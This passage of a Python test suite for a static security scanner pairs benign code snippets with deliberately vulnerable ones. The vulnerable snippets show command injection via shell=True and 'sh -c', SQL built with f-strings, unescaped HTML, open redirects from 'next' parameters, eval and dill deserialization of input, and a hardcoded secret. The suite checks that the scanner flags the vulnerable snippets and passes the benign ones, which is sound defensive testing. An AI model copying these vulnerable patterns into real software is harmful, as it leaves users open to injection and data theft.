            "    subprocess.Popen(pager_cmd, shell=True)\n"
        )
        tp_exec_kw = (
            "import subprocess\n"
            "def bad(user_bin):\n"
            "    subprocess.run(['ls'], executable=user_bin)\n"
        )
        tp_sh_append = (
            "import subprocess\n"
            "def bad(user_cmd):\n"
            "    cmd = ['sh', '-c']\n"
            "    cmd.append(user_cmd)\n"
            "    subprocess.run(cmd)\n"
        )
        self.assertNotIn("CWE-78", _cwes_in_tracker(fp_gradio, "gradio/cli/commands/build.py"))
        self.assertNotIn("CWE-78", _cwes_in_tracker(fp_extend, "pydantic_ai/docker.py"))
        self.assertIn("CWE-78", _cwes_in_tracker(tp_e_user, "tp_node_e.py"))
        self.assertIn("CWE-78", _cwes_in_tracker(tp_shlex, "tp_shlex.py"))
        self.assertIn("CWE-78", _cwes_in_tracker(tp_shell_true, "tp_pager.py"))
        self.assertIn("CWE-78", _cwes_in_tracker(tp_exec_kw, "tp_exec_kw.py"))
        self.assertIn("CWE-78", _cwes_in_tracker(tp_sh_append, "tp_sh_append.py"))

    def test_13_cwe601_django_reverse_resolve_url_vs_tainted_next(self):
        fp_reverse = (
            "from django.http import HttpResponseRedirect\n"
            "from django.urls import reverse, reverse_lazy\n"
            "from django.shortcuts import resolve_url\n"
            "def v(request, target_name):\n"
            "    a = HttpResponseRedirect(reverse('admin:' + target_name))\n"
            "    b = HttpResponseRedirect(reverse_lazy('dashboard'))\n"
            "    c = HttpResponseRedirect(resolve_url('home'))\n"
            "    return a\n"
        )
        tp_next = (
            "from django.http import HttpResponseRedirect\n"
            "def v(request):\n"
            "    return HttpResponseRedirect(request.GET['next'])\n"
        )
        self.assertNotIn("CWE-601", _cwes_in_tracker(fp_reverse, "dj_views.py"))
        self.assertIn("CWE-601", _cwes_in_tracker(tp_next, "dj_bad.py"))

    def test_14_cwe22_non_web_library_open_vs_secret_guard(self):
        import secret_scanner
        fp_open = (
            "import os\n"
            "def load(model_dir: str):\n"
            "    with open(os.path.join(model_dir, 'config.json'), 'r') as f:\n"
            "        return f.read()\n"
        )
        tp_web_open = (
            "from flask import request\n"
            "def read_f():\n"
            "    with open(request.args['path'], 'r') as f:\n"
            "        return f.read()\n"
        )
        self.assertNotIn("CWE-22", _cwes_in_tracker(fp_open, "transformers/modeling.py"))
        self.assertIn("CWE-22", _cwes_in_tracker(tp_web_open, "web_open.py"))
        sec = secret_scanner.scan_text("_THEPLATFORM_SECRET = 'S10BPXHMlb'\n", "sec.py")
        self.assertTrue(len(sec) >= 1)


class TestRound4Final13FPReductions(unittest.TestCase):
    """Verify the final 13 surgical FP root-cause fixes alongside strict 0-FN guards."""

    def test_01_cwe532_metadata_attrs_across_emitters_vs_real_tokens(self):
        fp_scopes = (
            "import logging\n"
            "logger = logging.getLogger(__name__)\n"
            "def check(provider, scopes):\n"
            "    credentials = get_creds(id_token='tok', access_token='acc')\n"
            "    logger.warning(f'Granted scopes {credentials.scopes} for provider {provider} do not include {scopes}')\n"
            "    logger.info('Meta: %s %s', credentials['scopes'], credentials.get('scope'))\n"
        )
        tp_creds = (
            "import logging\n"
            "log = logging.getLogger(__name__)\n"
            "logger = log\n"
            "def f(request_token, credentials):\n"
            "    log.debug(f'Fetch request token: {request_token!r}')\n"
            "    logger.info(f'{credentials.access_token}')\n"
            "    logger.info(f'{credentials.secret} {credentials.refresh_token}')\n"
            "    logger.info('%s', credentials)\n"
        )
        self.assertNotIn("CWE-532", _cwes_in_tracker(fp_scopes, "integrations.py"))
        self.assertIn("CWE-532", _cwes_in_tracker(tp_creds, "auth_leak.py"))

    def test_02_cwe79_mark_safe_escaped_as_ul_and_non_web_html_vs_xss(self):
        fp_mark_safe = (
            "from django.utils.safestring import mark_safe, SafeString\n"
            "from django.utils.html import format_html\n"
            "class Helper:\n"
            "    def errors(self):\n"
            "        return mark_safe('\\n'.join(self.form[f].errors.as_ul() for f in self.fields))\n"
            "    def ok_safe(self, val):\n"
            "        return SafeString(format_html('<span>{}</span>', val))\n"
        )
        fp_non_web_html = (
            "def wrap_queued_call(profiling):\n"
            "    profiling_html = f\"<p class='profile'> [ <a href='{profiling.webpath()}' download>Profile</a> ] </p>\"\n"
            "    return profiling_html\n"
        )
        tp_mark_safe = (
            "from django.utils.safestring import mark_safe\n"
            "def view(user_input, raw_user_items):\n"
            "    a = mark_safe(user_input)\n"
            "    b = mark_safe('\\n'.join(raw_user_items))\n"
            "    return a + b\n"
        )
        tp_web_fstr = (
            "from flask import Flask\n"
            "def view(user_input):\n"
            "    return f'<div>{user_input}</div>'\n"
        )
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_mark_safe, "django/contrib/admin/helpers.py"))
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_non_web_html, "modules/call_queue.py"))
        self.assertIn("CWE-79", _cwes_in_tracker(tp_mark_safe, "bad_marksafe.py"))
        self.assertIn("CWE-79", _cwes_in_tracker(tp_web_fstr, "bad_web_fstr.py"))

    def test_03_cwe117_scrapy_cli_opts_vs_impersonation_header(self):
        fp_scrapy = (
            "import logging\n"
            "from scrapy.http import Request\n"
            "logger = logging.getLogger(__name__)\n"
            "class Command:\n"
            "    def run(self, args, opts):\n"
            "        logger.error('Unable to find spider: %(spider)s', {'spider': opts.spider})\n"
            "        logger.error('Spider: %s', opts.spider)\n"
        )
        tp_impersonate = (
            "import logging\n"
            "from flask import request\n"
            "logger = logging.getLogger(__name__)\n"
            "def view(impersonate_header):\n"
            "    logger.info(f'Admin impersonation: {impersonate_header} {request.url}')\n"
        )
        self.assertNotIn("CWE-117", _cwes_in_tracker(fp_scrapy, "scrapy/commands/parse.py"))
        self.assertIn("CWE-117", _cwes_in_tracker(tp_impersonate, "web_log.py"))

    def test_04_cwe89_sqlalchemy_select_param_and_to_orm_vs_pct_sql(self):
        fp_select_param = (
            "import sqlalchemy as sa\n"
            "def _dashboard_target_ids(db, view_ids: sa.Select) -> set[int]:\n"
            "    return set(db.session.execute(view_ids).scalars())\n"
        )
        fp_to_orm = (
            "import sqlalchemy as sa\n"
            "def get_cal(session, date_filter, select_stmt):\n"
            "    select_stmt = date_filter.to_orm(select_stmt)\n"
            "    return session.execute(select_stmt).all()\n"
        )
        tp_pct = (
            "def run(cursor, func):\n"
            "    cursor.execute('SELECT %s()' % func)\n"
        )
        tp_text = (
            "import sqlalchemy as sa\n"
            "def run(session, user_id):\n"
            "    session.execute(sa.text(f'SELECT * FROM users WHERE id = {user_id}'))\n"
        )
        self.assertNotIn("CWE-89", _cwes_in_tracker(fp_select_param, "superset/delete.py"))
        self.assertNotIn("CWE-89", _cwes_in_tracker(fp_to_orm, "airflow/calendar.py"))
        self.assertIn("CWE-89", _cwes_in_tracker(tp_pct, "sql_pct.py"))
        self.assertIn("CWE-89", _cwes_in_tracker(tp_text, "sql_text.py"))

    def test_05_cwe601_local_reverse_and_preserved_filters_vs_next(self):
        fp_admin = (
            "from django.http import HttpResponseRedirect\n"
            "from django.urls import reverse\n"
            "from django.contrib.admin.templatetags.admin_urls import add_preserved_filters\n"
            "def resp(self, opts, obj):\n"
            "    post_url_continue = reverse('admin:app_model_change', args=(obj.pk,), current_app=self.admin_site.name)\n"
            "    post_url_continue = add_preserved_filters({'preserved_filters': '', 'opts': opts}, post_url_continue)\n"
            "    return HttpResponseRedirect(post_url_continue)\n"
        )
        tp_next = (
            "from django.http import HttpResponseRedirect\n"
            "def view(request):\n"
            "    next_url = request.POST.get('next')\n"
            "    return HttpResponseRedirect(next_url)\n"
        )
        self.assertNotIn("CWE-601", _cwes_in_tracker(fp_admin, "django/contrib/admin/options.py"))
        self.assertIn("CWE-601", _cwes_in_tracker(tp_next, "open_redirect.py"))

    def test_06_07_cwe78_annassign_self_attr_and_non_shell_starred_vs_shell_tps(self):
        fp_annassign = (
            "import subprocess\n"
            "class Container:\n"
            "    def __init__(self, port: int = 4566):\n"
            "        self.port = port\n"
            "    def start(self):\n"
            "        argv: list[str] = ['docker', 'run', '-d']\n"
            "        argv.append(f'--port={self.port}')\n"
            "        subprocess.run(argv, check=True)\n"
        )
        fp_ffmpeg = (
            "import subprocess\n"
            "def _ffmpeg(*args: str) -> None:\n"
            "    subprocess.run(['ffmpeg', '-hide_banner', '-loglevel', 'error', '-y', *args], check=True)\n"
        )
        tp_shlex = (
            "import subprocess, shlex\n"
            "def run(command):\n"
            "    subprocess.Popen(shlex.split(command))\n"
        )
        tp_sh_starred = (
            "import subprocess\n"
            "def run(*args):\n"
            "    subprocess.run(['sh', '-c', *args])\n"
        )
        tp_exec_kw = (
            "import subprocess\n"
            "def run(user_bin):\n"
            "    subprocess.run(['ls'], executable=user_bin)\n"
        )
        self.assertNotIn("CWE-78", _cwes_in_tracker(fp_annassign, "localstack/_container.py"))
        self.assertNotIn("CWE-78", _cwes_in_tracker(fp_ffmpeg, "eval_corpus.py"))
        self.assertIn("CWE-78", _cwes_in_tracker(tp_shlex, "cmd_shlex.py"))
        self.assertIn("CWE-78", _cwes_in_tracker(tp_sh_starred, "cmd_sh.py"))
        self.assertIn("CWE-78", _cwes_in_tracker(tp_exec_kw, "cmd_exec.py"))

    def test_08_cwe1333_delimiter_prefixed_negated_class_vs_redos(self):
        fp_regex = (
            "import re\n"
            "VALID_URL = r'<(?:iframe|script)[^>]+src=[\"\\'](?P<url>(?:https?:)?//(?:www\\.)?ultimedia\\.com/deliver/(?:generic|musique)(?:/[^/]+)*/(?:src|article)/[\\d+a-z]+)'\n"
            "def extract(u):\n"
            "    return re.match(VALID_URL, u)\n"
        )
        tp_dot_star = (
            "import re\n"
            "def f(s):\n"
            "    return re.match(r'(?:/.*)*', s)\n"
        )
        tp_a_plus = (
            "import re\n"
            "def f(s):\n"
            "    return re.match(r'(a+)+', s)\n"
        )
        self.assertNotIn("CWE-1333", _cwes_in_tracker(fp_regex, "digiteka.py"))
        self.assertIn("CWE-1333", _cwes_in_tracker(tp_dot_star, "redos1.py"))
        self.assertIn("CWE-1333", _cwes_in_tracker(tp_a_plus, "redos2.py"))

    def test_09_cwe22_non_web_urllib_open_vs_web_request_open(self):
        fp_ydl = (
            "import urllib.request\n"
            "def write_desc(descfn):\n"
            "    with compat_open(encodeFilename(descfn), 'w', encoding='utf-8') as f:\n"
            "        f.write('desc')\n"
        )
        tp_open = (
            "from flask import request\n"
            "def v():\n"
            "    return open(request.args['file']).read()\n"
        )
        self.assertNotIn("CWE-22", _cwes_in_tracker(fp_ydl, "youtube_dl/YoutubeDL.py"))
        self.assertIn("CWE-22", _cwes_in_tracker(tp_open, "web_file_open.py"))


class TestRound5BroadAuditFPReductions(unittest.TestCase):
    """Round-5 universal engine-wide FP eliminations with strict 0-FN shield guarantees."""

    def test_01_cwe79_django_template_nonweb_html_arg_and_mark_safe(self):
        fp_django_tpl = (
            "from django.template import loader\n"
            "def flatpage(request, f):\n"
            "    t = loader.select_template((f.template_name, 'flatpages/default.html'))\n"
            "    return t.render({'flatpage': f}, request)\n"
        )
        fp_nonweb_arg = (
            "def render_viz(node_name):\n"
            "    return draw_box(f'<div class=\"node\">{node_name}</div>')\n"
        )
        tp_web_fstr = (
            "from flask import request\n"
            "def page():\n"
            "    user_input = request.args.get('q')\n"
            "    return f'<div>{user_input}</div>'\n"
        )
        tp_mark_safe = (
            "from django.utils.safestring import mark_safe\n"
            "def v(user_input):\n"
            "    return mark_safe(user_input)\n"
        )
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_django_tpl, "django/contrib/flatpages/views.py"))
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_nonweb_arg, "visualization/interactive.py"))
        self.assertIn("CWE-79", _cwes_in_tracker(tp_web_fstr, "web_views.py"))
        self.assertIn("CWE-79", _cwes_in_tracker(tp_mark_safe, "unsafe_views.py"))

    def test_02_cwe89_identifier_preparer_param_bind_vs_sql_tps(self):
        fp_preparer = (
            "from sqlalchemy import text\n"
            "def drop_it(session, preparer, table_name):\n"
            "    q_tbl = preparer.format_table(table_name)\n"
            "    stmt = text(f'SELECT * FROM {q_tbl} WHERE id = :id')\n"
            "    return session.execute(stmt, {'id': 1})\n"
        )
        fp_param_var = (
            "def query_rows(cursor, sql_stmt: str, uid: int):\n"
            "    return cursor.execute(sql_stmt, (uid,))\n"
        )
        tp_pct = (
            "def run_fn(cursor, func):\n"
            "    cursor.execute('SELECT %s()' % func)\n"
        )
        tp_text_fstr = (
            "from sqlalchemy import text\n"
            "def get_user(session, user_id):\n"
            "    return session.execute(text(f'SELECT * FROM users WHERE id = {user_id}'))\n"
        )
        self.assertNotIn("CWE-89", _cwes_in_tracker(fp_preparer, "db/postgres/async_postgres.py"))
        self.assertNotIn("CWE-89", _cwes_in_tracker(fp_param_var, "db/runner.py"))
        self.assertIn("CWE-89", _cwes_in_tracker(tp_pct, "sql_interp.py"))
        self.assertIn("CWE-89", _cwes_in_tracker(tp_text_fstr, "sa_sqli.py"))

    def test_03_cwe78_closure_module_binop_vs_shell_interpreter_tps(self):
        fp_concat_cli = (
            "import subprocess, shutil\n"
            "def run_uv(flags):\n"
            "    base = [shutil.which('uv') or 'uv', 'run']\n"
            "    cmd = base + list(flags)\n"
            "    subprocess.run(cmd, check=True)\n"
        )
        tp_node_eval = (
            "import subprocess\n"
            "def run_js(user_code):\n"
            "    subprocess.run(['node', '-e', user_code])\n"
        )
        tp_pager_shell = (
            "import subprocess\n"
            "def page(pager_cmd):\n"
            "    subprocess.Popen(pager_cmd, shell=True)\n"
        )
        tp_append_sh = (
            "import subprocess\n"
            "def run(user_cmd):\n"
            "    cmd = ['sh', '-c']\n"
            "    cmd.append(user_cmd)\n"
            "    subprocess.run(cmd)\n"
        )
        self.assertNotIn("CWE-78", _cwes_in_tracker(fp_concat_cli, "mcp/cli/cli.py"))
        self.assertIn("CWE-78", _cwes_in_tracker(tp_node_eval, "node_eval.py"))
        self.assertIn("CWE-78", _cwes_in_tracker(tp_pager_shell, "pager.py"))
        self.assertIn("CWE-78", _cwes_in_tracker(tp_append_sh, "sh_append.py"))

    def test_04_cwe117_and_cwe532_metrics_vs_api_token_and_impersonation(self):
        fp_llm_metrics = (
            "import logging\n"
            "logger = logging.getLogger(__name__)\n"
            "def stats(usage, context_tokens, cached_tokens, token_budget):\n"
            "    tokens_used = context_tokens + cached_tokens\n"
            "    logger.info('Usage %s / %s (limit=%s)', tokens_used, usage.token_limit, token_budget)\n"
        )
        fp_scrapy_cmd = (
            "import logging\n"
            "logger = logging.getLogger(__name__)\n"
            "def run(url, response):\n"
            "    logger.info('Crawled %s from %s', url, response.url)\n"
        )
        tp_print_api_token = (
            "def auth_cmd(api_token):\n"
            "    print(api_token)\n"
        )
        tp_creds_access = (
            "import logging\n"
            "logger = logging.getLogger(__name__)\n"
            "def log_cred(credentials):\n"
            "    logger.info(f'{credentials.access_token}')\n"
        )
        tp_impersonate = (
            "import logging\n"
            "from flask import request\n"
            "logger = logging.getLogger(__name__)\n"
            "def view():\n"
            "    impersonate_header = request.headers.get('X-Impersonate')\n"
            "    logger.info(f'Admin impersonation: {impersonate_header} {request.url}')\n"
        )
        self.assertNotIn("CWE-532", _cwes_in_tracker(fp_llm_metrics, "agent/service.py"))
        self.assertNotIn("CWE-117", _cwes_in_tracker(fp_scrapy_cmd, "scrapy/commands/parse.py"))
        self.assertIn("CWE-532", _cwes_in_tracker(tp_print_api_token, "auth_command.py"))
        self.assertIn("CWE-532", _cwes_in_tracker(tp_creds_access, "oauth_log.py"))
        self.assertIn("CWE-117", _cwes_in_tracker(tp_impersonate, "web_impersonate.py"))

    def test_05_cwe22_cwe502_cwe798_cwe601_long_tail(self):
        fp_nonweb_rm = (
            "import os\n"
            "def cleanup(tmp_path):\n"
            "    os.remove(tmp_path)\n"
        )
        fp_posthog = (
            "POSTHOG_API_KEY = 'phc_a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6'\n"
        )
        fp_oauth_redirect = (
            "from flask import redirect\n"
            "def login(client):\n"
            "    uri, state = client.create_authorization_url('https://example.com/cb')\n"
            "    return redirect(uri)\n"
        )
        tp_rm_req = (
            "import os\n"
            "from flask import request\n"
            "def delete():\n"
            "    os.remove(request.args['path'])\n"
        )
        tp_secret = "_THEPLATFORM_SECRET = 'S10BPXHMlb'\n"
        tp_redirect = (
            "from django.http import HttpResponseRedirect\n"
            "def go(request):\n"
            "    return HttpResponseRedirect(request.GET['next'])\n"
        )
        self.assertNotIn("CWE-22", _cwes_in_tracker(fp_nonweb_rm, "convert_tok.py"))
        self.assertNotIn("CWE-798", _cwes_in_tracker(fp_posthog, "telemetry.py"))
        self.assertNotIn("CWE-601", _cwes_in_tracker(fp_oauth_redirect, "flask_client/apps.py"))
        self.assertIn("CWE-22", _cwes_in_tracker(tp_rm_req, "web_delete.py"))
        self.assertIn("CWE-798", _cwes_in_tracker(tp_secret, "theplatform.py"))
        self.assertIn("CWE-601", _cwes_in_tracker(tp_redirect, "django_redirect.py"))

    def test_06_top25_clusters_fp_suppression_and_0fn_shield(self):
        # 1. CWE-78: non-web subprocess.Popen([command, *args]) with shell=False
        fp_win32_popen = (
            "import subprocess\n"
            "def spawn(command, args):\n"
            "    return subprocess.Popen([command, *args], stdout=subprocess.PIPE)\n"
        )
        # 2. CWE-117: non-web client logging without web framework import
        fp_mcp_client_log = (
            "import logging\n"
            "logger = logging.getLogger(__name__)\n"
            "def handle(method, request):\n"
            "    meta = request.params.meta if request.params else None\n"
            "    logger.exception('client callback for %r returned an invalid result', method)\n"
            "    return meta\n"
        )
        # 3 & 11 & 16. CWE-89: bare non-web DB query param, identifier quoter DDL, self-reassigned ORM stmt
        fp_mysql_loader = (
            "import mysql.connector\n"
            "def load(conn, query: str):\n"
            "    cur = conn.cursor()\n"
            "    cur.execute(query)\n"
        )
        fp_oracle_ddl = (
            "def _quote_identifier(name: str) -> str:\n"
            "    return f'\"{name}\"'\n"
            "def create_tbl(cursor, table, dimensions):\n"
            "    table_name = _quote_identifier(table)\n"
            "    ddl = f'CREATE TABLE {table_name} (id VARCHAR2(255), VECTOR({dimensions}, FLOAT32))'\n"
            "    cursor.execute(ddl)\n"
        )
        fp_pg_reassigned_stmt = (
            "from sqlalchemy import select\n"
            "async def query_rows(session, tbl, run_id):\n"
            "    stmt = select(tbl)\n"
            "    if run_id is not None:\n"
            "        stmt = stmt.where(tbl.c.run_id == run_id)\n"
            "    return await session.execute(stmt)\n"
        )
        # 4. CWE-532: OAuth metadata attribute & static string
        fp_oauth_resource_log = (
            "import logging\n"
            "logger = logging.getLogger(__name__)\n"
            "def check_auth(auth_info, expected):\n"
            "    logger.warning('Bearer token resource %r != %s', auth_info.resource, expected)\n"
            "    logger.warning('Invalid bearer token')\n"
        )
        # 5. CWE-798: provider SDK placeholder sentinel
        fp_openai_sentinel = (
            "def build_client():\n"
            "    api_key = 'api-key-not-set'\n"
            "    return api_key\n"
        )
        # 6 & 13. CWE-1333: delimiter-guarded non-backtracking regexes
        fp_oracle_re = (
            "import re\n"
            "_ID_RE = re.compile(r'^(?:\"[^\"]+\"|[A-Za-z_][A-Za-z0-9_$#]*)(?:\\.(?:\"[^\"]+\"|[A-Za-z_][A-Za-z0-9_$#]*))*$')\n"
        )
        fp_stats_re = (
            "import re\n"
            "ASSIGNED = re.compile(r'^(?:&(?![A-Za-z_][\\w.-]*=)[^\\s&,;]*)*$')\n"
        )
        # 8 & 18 & 22. CWE-79: Django form errors mark_safe, offline HTML viz, numeric binop debug template
        fp_django_admin_errors = (
            "from django.utils.safestring import mark_safe\n"
            "def render_errs(form):\n"
            "    return mark_safe('\\n'.join(form[f].errors.as_ul() for f in form).strip('\\n'))\n"
        )
        fp_offline_viz = (
            "import tempfile, webbrowser\n"
            "def show_html(node_label):\n"
            "    html_doc = f'<div>{node_label}</div>'\n"
            "    return html_response_helper(html_doc)\n"
        )
        fp_litestar_debug = (
            "from html import escape\n"
            "def fmt_lines(lines, line_no, frame_index, tpl):\n"
            "    return [tpl.format(num=line_no - frame_index + i, line=escape(l).replace(' ', '&nbsp;')) for i, l in enumerate(lines)]\n"
        )
        # 10, 12, 14, 15, 17, 19, 20, 21, 24, 25
        fp_brightdata_client = (
            "import aiohttp\n"
            "def run_tool():\n"
            "    try:\n"
            "        return fetch()\n"
            "    except TimeoutError as e:\n"
            "        return f'Request timed out: {e!s}'\n"
        )
        fp_httpx_cli = (
            "import click\n"
            "def parse_auth(password):\n"
            "    if password == '-':\n"
            "        password = click.prompt('Password', hide_input=True)\n"
            "    return password\n"
        )
        fp_repl_tabs_open = (
            "import os\n"
            "def log_tabs():\n"
            "    tabs_file = os.environ.get('BU_TABS_FILE')\n"
            "    if tabs_file:\n"
            "        open(tabs_file, 'a').close()\n"
        )
        fp_socket_probe = (
            "import socket\n"
            "def check_port(host, port):\n"
            "    socket.create_connection((host, port), timeout=5).close()\n"
        )
        fp_a2a_state_bool = (
            "def is_auth(request):\n"
            "    return bool(getattr(request.state, 'authenticated', False))\n"
        )
        fp_sandbox_stdin = (
            "def send_tok(child, token):\n"
            "    child.stdin.write((token + '\\n').encode())\n"
        )
        fp_oauth_logout = (
            "from flask import redirect\n"
            "from django.http import HttpResponseRedirect\n"
            "def f1(client):\n"
            "    res = client.create_logout_url('https://idp.example/logout')\n"
            "    return redirect(res['url'])\n"
            "def f2(client):\n"
            "    res = client.create_logout_url('https://idp.example/logout')\n"
            "    return HttpResponseRedirect(res['url'])\n"
        )
        fp_celpy_env = (
            "def compile_expr(src):\n"
            "    from celpy import Environment\n"
            "    env = Environment()\n"
            "    return env.compile(src)\n"
        )
        fp_django_oauth1_protector = (
            "class DjangoResourceProtector:\n"
            "    def get_token_credential(self, request):\n"
            "        return TokenModel.objects.get(key=request.oauth_token)\n"
        )
        # Kept-loud security positives (#7, #9, #23)
        tp_repl_eval = "def run_cell(code_obj, ns):\n    return eval(code_obj, ns)\n"
        tp_dill_loads = "import dill, base64\ndef restore(payload):\n    return dill.loads(base64.b64decode(payload))\n"
        tp_xml_xxe = "from xml.etree import ElementTree\ndef parse(xml_bytes):\n    return ElementTree.fromstring(xml_bytes)\n"

        self.assertNotIn("CWE-78", _cwes_in_tracker(fp_win32_popen, "win32/utilities.py"))
        self.assertNotIn("CWE-117", _cwes_in_tracker(fp_mcp_client_log, "mcp/client/session.py"))
        self.assertNotIn("CWE-89", _cwes_in_tracker(fp_mysql_loader, "mysql_loader.py"))
        self.assertNotIn("CWE-89", _cwes_in_tracker(fp_oracle_ddl, "oracle_vector_search.py"))
        self.assertNotIn("CWE-89", _cwes_in_tracker(fp_pg_reassigned_stmt, "async_postgres.py"))
        self.assertNotIn("CWE-532", _cwes_in_tracker(fp_oauth_resource_log, "bearer_auth.py"))
        self.assertNotIn("CWE-798", _cwes_in_tracker(fp_openai_sentinel, "providers/openai.py"))
        self.assertNotIn("CWE-1333", _cwes_in_tracker(fp_oracle_re, "vector_search.py"))
        self.assertNotIn("CWE-1333", _cwes_in_tracker(fp_stats_re, "telemetry/stats.py"))
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_django_admin_errors, "django/contrib/admin/helpers.py"))
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_offline_viz, "visualization/renderers/interactive.py"))
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_litestar_debug, "responses/_debug_response.py"))
        self.assertNotIn("CWE-209", _cwes_in_tracker(fp_brightdata_client, "brightdata_dataset.py"))
        self.assertNotIn("CWE-287", _cwes_in_tracker(fp_httpx_cli, "httpx/_main.py"))
        self.assertNotIn("CWE-22", _cwes_in_tracker(fp_repl_tabs_open, "repl/worker.py"))
        self.assertNotIn("CWE-319", _cwes_in_tracker(fp_socket_probe, "harness_cloud.py"))
        self.assertNotIn("CWE-704", _cwes_in_tracker(fp_a2a_state_bool, "a2a/context.py"))
        self.assertNotIn("CWE-312", _cwes_in_tracker(fp_sandbox_stdin, "sandbox/runtime.py"))
        self.assertNotIn("CWE-601", _cwes_in_tracker(fp_oauth_logout, "integrations/oauth_apps.py"))
        self.assertNotIn("CWE-116", _cwes_in_tracker(fp_celpy_env, "flow/expressions.py"))
        self.assertNotIn("CWE-862", _cwes_in_tracker(fp_django_oauth1_protector, "django_oauth1/resource_protector.py"))
        self.assertIn("CWE-95", _cwes_in_tracker(tp_repl_eval, "repl/worker.py"))
        self.assertIn("CWE-502", _cwes_in_tracker(tp_dill_loads, "code_mode.py"))
        self.assertIn("CWE-611", _cwes_in_tracker(tp_xml_xxe, "sitemap_reader.py"))

    def test_round6_top30_clusters_zero_fp_and_strict_zero_fn_shield(self):
        # Clean FP cluster patterns that MUST remain suppressed
        self.assertNotIn("CWE-78", _cwes_in_tracker(
            "import sys, os, subprocess\n"
            "def run_ins(uv_cmd):\n"
            "    npx_cmd = 'npx'\n"
            "    shell = sys.platform == 'win32'\n"
            "    subprocess.run([npx_cmd, '@modelcontextprotocol/inspector'] + uv_cmd, check=True, env=dict(os.environ.items()), shell=shell)\n",
            "mcp/cli/cli.py",
        ))
        self.assertNotIn("CWE-117", _cwes_in_tracker(
            "import logging\nfrom uuid import UUID\n"
            "logger = logging.getLogger(__name__)\n"
            "async def handle(request):\n"
            "    session_id_param = request.query_params.get('session_id')\n"
            "    try:\n        UUID(hex=session_id_param)\n"
            "    except ValueError:\n        logger.warning(f'Received invalid session ID: {session_id_param}')\n",
            "mcp/server/sse.py",
        ))
        self.assertNotIn("CWE-117", _cwes_in_tracker(
            "import os, urllib.parse\n"
            "def login(request):\n"
            "    if space_host := os.getenv('SPACE_HOST'):\n"
            "        space_host = space_host.split(',')[0]\n"
            "        redirect_uri = f'https://{space_host}/login/callback?{urllib.parse.urlencode({\"state\": \"1\"})}'\n"
            "        print(f'Redirect URI: {redirect_uri}')\n",
            "gradio/oauth.py",
        ))
        self.assertNotIn("CWE-89", _cwes_in_tracker(
            "import mysql.connector\n"
            "def load(self, source):\n"
            "    query = source.source\n"
            "    try:\n        conn = mysql.connector.connect(database='db')\n"
            "        with conn.cursor() as cursor:\n            cursor.execute(query)\n"
            "    except Exception as e:\n        raise ValueError(f'Failed to load data from MySQL: {e}')\n",
            "rag/loaders/mysql_loader.py",
        ))
        self.assertNotIn("CWE-89", _cwes_in_tracker(
            "def search(cursor, table, existing_tables):\n"
            "    if table not in existing_tables:\n        raise ValueError('Invalid table')\n"
            "    cursor.execute(f'SHOW COLUMNS FROM {table}')\n",
            "singlestore_search_tool.py",
        ))
        self.assertNotIn("CWE-89", _cwes_in_tracker(
            "from sqlalchemy import text, select\n"
            "async def update_it(self, sess, table, session_name):\n"
            "    table_ref = self.dialect.identifier_preparer.format_table(table)\n"
            "    await sess.execute(text(f'UPDATE {table_ref} SET x = :x'), {'x': 1})\n"
            "    stmt = select(table).where(table.c.name.ilike(f'%{session_name}%'))\n"
            "    stmt = apply_sorting(stmt)\n"
            "    stmt = stmt.limit(10)\n"
            "    await sess.execute(stmt)\n",
            "db/postgres/async_postgres.py",
        ))
        self.assertNotIn("CWE-89", _cwes_in_tracker(
            "def text(kind):\n    return str(kind)\n"
            "def run(items):\n    return [text(k) for k in items]\n",
            "codex_sessions.py",
        ))
        self.assertNotIn("CWE-532", _cwes_in_tracker(
            "import logging\nlogger = logging.getLogger(__name__)\n"
            "def refresh(client, token_url, refresh_token):\n"
            "    response = client.post(token_url, data={'refresh_token': refresh_token})\n"
            "    if not response.is_success:\n"
            "        logger.warning(f'OAuth2 token refresh failed: {response.status_code}')\n",
            "auth/oauth2.py",
        ))
        self.assertNotIn("CWE-798", _cwes_in_tracker(
            "_SECRET_NAME = r'(?-i:[A-Z0-9_]*(?:KEY|TOKEN|SECRET|PASSWORD|PASSWD|CREDENTIALS?)[A-Z0-9_]*)'\n",
            "artifact_scanning/_scanner.py",
        ))
        self.assertNotIn("CWE-1333", _cwes_in_tracker(
            "import re\n"
            "_R1 = re.compile(r'(?<!\\d)\\d*[<>]+&?\\s*[^\\s;&|<>()]*')\n"
            "_R2 = re.compile(r'^(?:env\\s+)?(?:\\w+=\\S*\\s+)*')\n",
            "permissions/_rules.py",
        ))
        self.assertNotIn("CWE-79", _cwes_in_tracker(
            "from django.utils.safestring import mark_safe\n"
            "from django.utils.html import conditional_escape\n"
            "from django.utils.translation import ngettext\n"
            "def ulist(value, max_items=10, autoescape=True):\n"
            "    escaper = conditional_escape if autoescape else (lambda x: x)\n"
            "    def list_formatter(items):\n"
            "        return '\\n'.join('<li>%s</li>' % escaper(x) for x in items)\n"
            "    rendered = list_formatter(value)\n"
            "    rem = '<li>%s</li>' % (ngettext('%(count)d more', '%(count)d more', max_items) % {'count': max_items})\n"
            "    return mark_safe(rendered + rem)\n",
            "django/contrib/admin/templatetags/admin_filters.py",
        ))
        self.assertNotIn("CWE-287", _cwes_in_tracker(
            "def setup(auth):\n    return 1 if auth == 'oauth' else 0\n",
            "pydantic_ai/mcp.py",
        ))
        self.assertNotIn("CWE-209", _cwes_in_tracker(
            "from fastapi import APIRouter\n"
            "def _validate(val):\n"
            "    try:\n        return val.model_validate(), []\n"
            "    except Exception as exc:\n        return None, _regen(errors=exc.errors(include_url=False))\n",
            "fastapi/_compat/v2.py",
        ))
        self.assertNotIn("CWE-319", _cwes_in_tracker(
            "import socket\ndef wait_port(host, port):\n"
            "    with socket.create_connection((host, port), timeout=1.0):\n        pass\n",
            "modal/_runtime/asgi.py",
        ))
        self.assertNotIn("CWE-601", _cwes_in_tracker(
            "from flask import redirect, url_for, request\n"
            "class V:\n    def do(self):\n"
            "        return redirect(url_for(f'{self.appbuilder.sm.auth_view.__class__.__name__}.login', next=request.url))\n",
            "superset/extensions/view.py",
        ))
        self.assertNotIn("CWE-601", _cwes_in_tracker(
            "from django.http import HttpResponseRedirect\n"
            "from django.urls import reverse\n"
            "from django.contrib.admin.templatetags.admin_urls import add_preserved_filters\n"
